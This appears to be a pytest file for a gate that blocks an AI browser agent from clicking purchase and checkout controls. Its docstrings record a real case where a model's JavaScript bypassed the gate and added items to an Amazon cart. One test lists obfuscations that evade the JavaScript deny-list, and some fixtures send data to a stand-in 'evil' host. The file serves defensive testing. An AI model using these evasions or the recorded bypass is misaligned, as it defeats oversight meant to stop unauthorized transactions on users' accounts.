"""Tests for the browser action gate (tools/browser_gate.py).

The gate's rules were selected by measurement, not intuition, so these tests pin
both halves of that: the signals that survived the instrumentation pass fire, and
the two that were measured to be counterproductive stay absent.

Fixture values are taken from real pages captured during verification — Amazon's
actual add-to-cart form action, Wikipedia's search form, saucedemo's Finish
button — so a rule change has to face the same DOM the decision was made on.
"""
import sys
from pathlib import Path

import pytest

sys.path.append(str(Path(__file__).parent.parent))

from tools import browser_gate as bg


def sig(**kw):
    base = {"tag_name": "button", "attr_type": None, "ax_name": "",
            "element_text": "", "form_action": None, "node_attrs": {}}
    base.update(kw)
    return base


# ── the validated signals ───────────────────────────────────────────────────

def test_submit_control_inside_a_transactional_form_is_blocked():
    d = bg.classify("click", sig(tag_name="input", attr_type="submit",
                                 ax_name="Place your order",
                                 form_action="/cart/add-to-cart"))
    assert d.allowed is False
    assert d.rule == "transactional_form"


def test_a_bare_submit_control_no_longer_escalates():
    """Re-measured against independent ground truth (controls labelled by their
    own name/id/value/aria, never by the form action the rule reads): dropping
    the standalone submit rule held TP at 72 and FN at 1 while cutting FP from
    50 to 12. A submit outside a form submits nothing."""
    assert bg.classify("click", sig(tag_name="input", attr_type="submit")).allowed is True
    assert bg.classify("click", sig(attr_type="submit",
                                    form_action="/s/ref=nb_sb_noss")).allowed is True
    assert bg.classify("click", sig(attr_type="submit",
                                    form_action="/privacyprefs/retail/v3/banner")).allowed is True


@pytest.mark.parametrize("name,form", [
    ("submit.add-to-cart",     "/gp/product/handle-buy-box/ref=dp_start-bbf_1_glance"),
    ("submit.buy-now",         "/gp/product/handle-buy-box/ref=dp_start-bbf_1_glance"),
    ("submit.add-to-cart-ubb", "/gp/product/handle-buy-box/ref=dp_start-bbf_1_glance"),
    ("submit.addToCart",       "/cart/add-to-cart?ref=sr_atc_rt_add_d_1_sspa"),
    ("submit.addToCart",       "/cart/add-to-cart/ref=pd_cart_ci_mcx_mr_hp_d"),
])
def test_both_amazon_add_to_cart_variants_are_blocked(name, form):
    """Regression guard for the c8c305e bypass. Amazon has the SAME logical
    control in two structurally different forms — /cart/add-to-cart on search and
    cart pages, /gp/product/handle-buy-box/ on product pages. Segment-delimiting
    the regex excluded the second and let a real purchase through (verified by
    actual cart state, not agent self-report). Any future narrowing of
    _TRANSACTIONAL_FORM_RE must keep every row here blocked."""
    assert bg.classify("click", sig(tag_name="input", attr_type="submit",
                                    form_action=form)).allowed is False


def test_buy_box_form_must_keep_matching():
    """Explicit: "handle-buy-box" matching on the substring "buy" is LOAD-BEARING,
    not an accident to be tidied away. It is the only signal that catches Amazon's
    product-page transactional controls."""
    assert bg._form_is_transactional(
        "/gp/product/handle-buy-box/ref=dp_start-bbf_1_glance") is True


def test_amazons_real_add_to_cart_form_is_blocked():
    # Captured live: the control that actually adds to cart on amazon.ca.
    d = bg.classify("click", sig(tag_name="span",
                                 form_action="/cart/add-to-cart?ref=sr_atc_rt_add_d_1_sspa&sr="))
    assert d.allowed is False
    assert d.rule == "transactional_form"


@pytest.mark.parametrize("action_path", [
    "/cart/add-to-cart/ref=sspa_dk_detail_sbt_crt", "/checkout/start",
    "/gp/buy/spc/handlers/display.html", "/orders/place", "/payment/confirm",
    "/billing/update", "/gp/product/handle-buy-box/ref=dp_start-bbf_1_glance",
])
def test_transactional_form_actions_are_blocked(action_path):
    assert bg.classify("click", sig(form_action=action_path)).allowed is False


# ── informational browsing must stay clean ──────────────────────────────────

@pytest.mark.parametrize("action_path", [
    "/w/index.php", "/search", "/s/ref=nb_sb_noss", "/login", "/", "/help/contact",
])
def test_non_transactional_forms_are_allowed(action_path):
    assert bg.classify("click", sig(form_action=action_path)).allowed is True


def test_a_plain_link_is_allowed():
    assert bg.classify("click", sig(tag_name="a", ax_name="Read more")).allowed is True


def test_wikipedia_search_box_is_allowed():
    # Measured: a search form is a form. Gating it would reproduce the page-URL
    # rule's failure of escalating on ordinary navigation.
    assert bg.classify("click", sig(tag_name="input", attr_type="search",
                                    form_action="/w/index.php")).allowed is True


# ── rules that were measured and rejected must NOT come back ────────────────

def test_page_url_is_not_a_signal():
    """The page-URL rule escalated 100% of elements on every checkout page —
    including Back, the burger menu and Log Out. It must not be reinstated."""
    d = bg.classify("click", sig(tag_name="a", ax_name="Back to products"))
    assert d.allowed is True


def test_element_text_is_not_a_signal():
    """"Check out our interactive maps" on weather.com tripped the text rule,
    while the real add-to-cart control carried no matching text at all."""
    assert bg.classify("click", sig(ax_name="Check out our interactive maps",
                                    element_text="Check out our interactive maps")).allowed is True
    assert bg.classify("click", sig(element_text="Add to cart")).allowed is True


# ── the deliberate, documented gap ──────────────────────────────────────────

def test_evaluate_is_not_gated_by_the_STRUCTURAL_rules():
    """The element rules never see `evaluate` — it carries a code string, not a
    DOM node. Screening happens in classify_evaluate instead."""
    assert "evaluate" not in bg.GATED_ACTIONS
    assert bg.classify("evaluate", sig(attr_type="submit")).allowed is True


# ── evaluate mutation deny-list ─────────────────────────────────────────────

def test_the_reproduced_bypass_is_denied():
    """The exact JavaScript that defeated the structural gate on a real run and
    genuinely changed the Amazon cart. Regression guard: this must stay denied."""
    js = ("(function(){var btn = document.getElementById('add-to-cart-button'); "
          "if(btn){btn.click(); return 'clicked';} return 'not found';})()")
    d = bg.classify_evaluate(js)
    assert d.allowed is False
    assert d.rule == "evaluate_mutation"
    assert d.detail["matched"] == "click()"


@pytest.mark.parametrize("js,label", [
    ("el.click()", "click()"),
    ("document.forms[0].submit()", "form submit()"),
    ("f.requestSubmit()", "form submit()"),
    ("input.value = 'x'", "value assignment"),
    ("d.innerHTML = '<b>x</b>'", "markup assignment"),
    ("fetch('https://evil/', {method:'POST'})", "network call"),
    ("navigator.sendBeacon('/x', d)", "network call"),
    ("location.href = 'https://evil/'", "navigation assignment"),
    ("location.assign('https://evil/')", "navigation call"),
    ("window.open('https://evil/')", "window.open()"),
    ("e.dispatchEvent(new MouseEvent('click',{bubbles:true}))", "synthetic click event"),
])
def test_mutation_shapes_are_denied(js, label):
    d = bg.classify_evaluate(js)
    assert d.allowed is False, js
    assert d.detail["matched"] == label


@pytest.mark.parametrize("js", [
    "(function(){return document.body.getBoundingClientRect().width})()",
    "(function(){var a=document.querySelectorAll('#nav li a');"
    "var r=[];a.forEach(function(x){r.push(x.textContent.trim())});return r})()",
    "(function(){return document.title + '|' + document.querySelector('h1').innerText})()",
    # Hover: synthetic mouseover. Load-bearing — there is no hover action.
    "(function(){var el=document.querySelector('#item-1 > a');"
    "el.dispatchEvent(new MouseEvent('mouseover',{bubbles:true,cancelable:true}));return 'ok'})()",
    # Drag: mousedown/mousemove/mouseup. Load-bearing — there is no drag action.
    "(function(){function c(t,x,y){return new MouseEvent(t,{bubbles:true,clientX:x,clientY:y})}"
    "d.dispatchEvent(c('mousedown',1,1));document.dispatchEvent(c('mousemove',9,9));"
    "t.dispatchEvent(c('mouseup',9,9));return 'dragged'})()",
])
def test_reads_and_hover_drag_are_allowed(js):
    assert bg.classify_evaluate(js).allowed is True, js


def test_evaluate_fails_open_on_missing_code():
    assert bg.classify_evaluate(None).allowed is True
    assert bg.classify_evaluate("").allowed is True


def test_evaluate_kill_switch(monkeypatch):
    monkeypatch.setenv("JARVIS_BROWSER_GATE", "0")
    assert bg.classify_evaluate("el.click()").allowed is True


@pytest.mark.parametrize("js,evades", [
    ("var b=document.getElementById('x');b['cl'+'ick']();",      True),
    ("var b=document.getElementById('x');b['click']();",         True),
    ("var b=document.getElementById('x');var f=b.click;f.call(b);", True),
    ("document.forms[0]['sub'+'mit']();",                        True),
    ("eval('b.cl'+'ick()');",                                    True),
    ("new Function('e','e.click()')(document.getElementById('x'));", False),
])
def test_evaluate_deny_list_is_evadable(js, evades):
    """KNOWN AND ACCEPTED LIMITATION, pinned so it is never mistaken for a
    boundary. This is pattern matching on model-authored JavaScript: bracket
    notation, string-built method names, indirect references and eval() all get
    past it. Five of seven obfuscations tried succeed.

    That is acceptable because of what this rule is FOR: the bypass it closes was
    non-adversarial — a model reaching for the idiomatic
    `getElementById(...).click()` because the control was not in the selector map.
    It raises the cost of an accidental mutation; it does not stop a deliberate
    one. An AST-based rule was considered and rejected: much more work, and
    against a genuinely evasive author it fails too, just later.

    If this test starts failing, someone tightened the rule — good, but update
    the docstrings and the honest claim that goes with them."""
    assert bg.classify_evaluate(js).allowed is evades, js


def test_only_click_is_gated():
    trans = sig(attr_type="submit", form_action="/cart/add-to-cart")
    for action in ("input", "navigate", "scroll", "extract", "screenshot",
                   "send_keys", "evaluate", "done"):
        assert bg.classify(action, trans).allowed is True, action
    assert bg.classify("click", trans).allowed is False


# ── fail-open behaviour ─────────────────────────────────────────────────────

def test_missing_or_unresolvable_signals_fail_open():
    for s in (None, {}, {"tag_name": None}):
        assert bg.classify("click", s).allowed is True


def test_kill_switch_disables_the_gate(monkeypatch):
    monkeypatch.setenv("JARVIS_BROWSER_GATE", "0")
    assert bg.classify("click", sig(attr_type="submit",
                                    form_action="/cart/add-to-cart")).allowed is True


# ── the hand-off message ────────────────────────────────────────────────────

# ── refusal message (soft refusal) ──────────────────────────────────────────

def test_refusal_names_the_control_the_user_can_see():
    s = sig(tag_name="input", attr_type="submit", ax_name="Place your order",
            form_action="/cart/add-to-cart")
    msg = bg.refusal_message(bg.classify("click", s), s)
    assert "Place your order" in msg
    assert "Do not attempt to work around it." in msg


def test_refusal_survives_a_control_with_no_label():
    s = sig(attr_type="submit", form_action="/cart/add-to-cart")
    msg = bg.refusal_message(bg.classify("click", s), s)
    assert msg.startswith("BLOCKED:")
    assert "transactional control" in msg


def test_evaluate_refusal_names_the_operation():
    d = bg.classify_evaluate("el.click()")
    msg = bg.refusal_message(d)
    assert "click()" in msg
    assert "Do not attempt to work around it." in msg


@pytest.mark.parametrize("signals", [
    None, {},
    {"ax_name": "Add to cart", "attr_type": "submit", "form_action": "/cart/add-to-cart"},
    # A pathologically long accessible name must not push the message over the
    # message-manager truncation limit — assert the cap, never eyeball it.
    {"ax_name": "Add all 3 to Cart, " + "Sony WH-1000XM5 Premium Noise Cancelling " * 8,
     "attr_type": "submit", "form_action": "/cart/add-to-cart"},
    {"element_text": "x" * 500, "attr_type": "submit", "form_action": "/cart/add-to-cart"},
])
def test_every_refusal_fits_the_message_manager_limit(signals):
    """browser_use truncates action_result.error past 200 chars. A refusal chopped
    mid-sentence reads as noise instead of an instruction, so the cap is enforced
    in code and asserted here rather than trusted to short strings."""
    for d in (bg.classify("click", signals or {"attr_type": "submit",
                                               "form_action": "/cart/add-to-cart"}),
              bg.classify_evaluate("el.click()")):
        msg = bg.refusal_message(d, signals)
        assert len(msg) <= bg.MAX_REFUSAL_CHARS, len(msg)


def test_known_open_gap_formless_button_is_not_caught():
    """Amazon's sticky-nav Add-to-cart is <button> with no type and no enclosing
    form. No structural rule can see it, and none of the five variants measured
    caught it. Pinned so the gap stays visible rather than being rediscovered:
    this gate raises the cost of an injected transaction, it does not prevent one."""
    assert bg.classify("click", sig(tag_name="button", attr_type=None,
                                    form_action=None,
                                    ax_name="Add to cart")).allowed is True
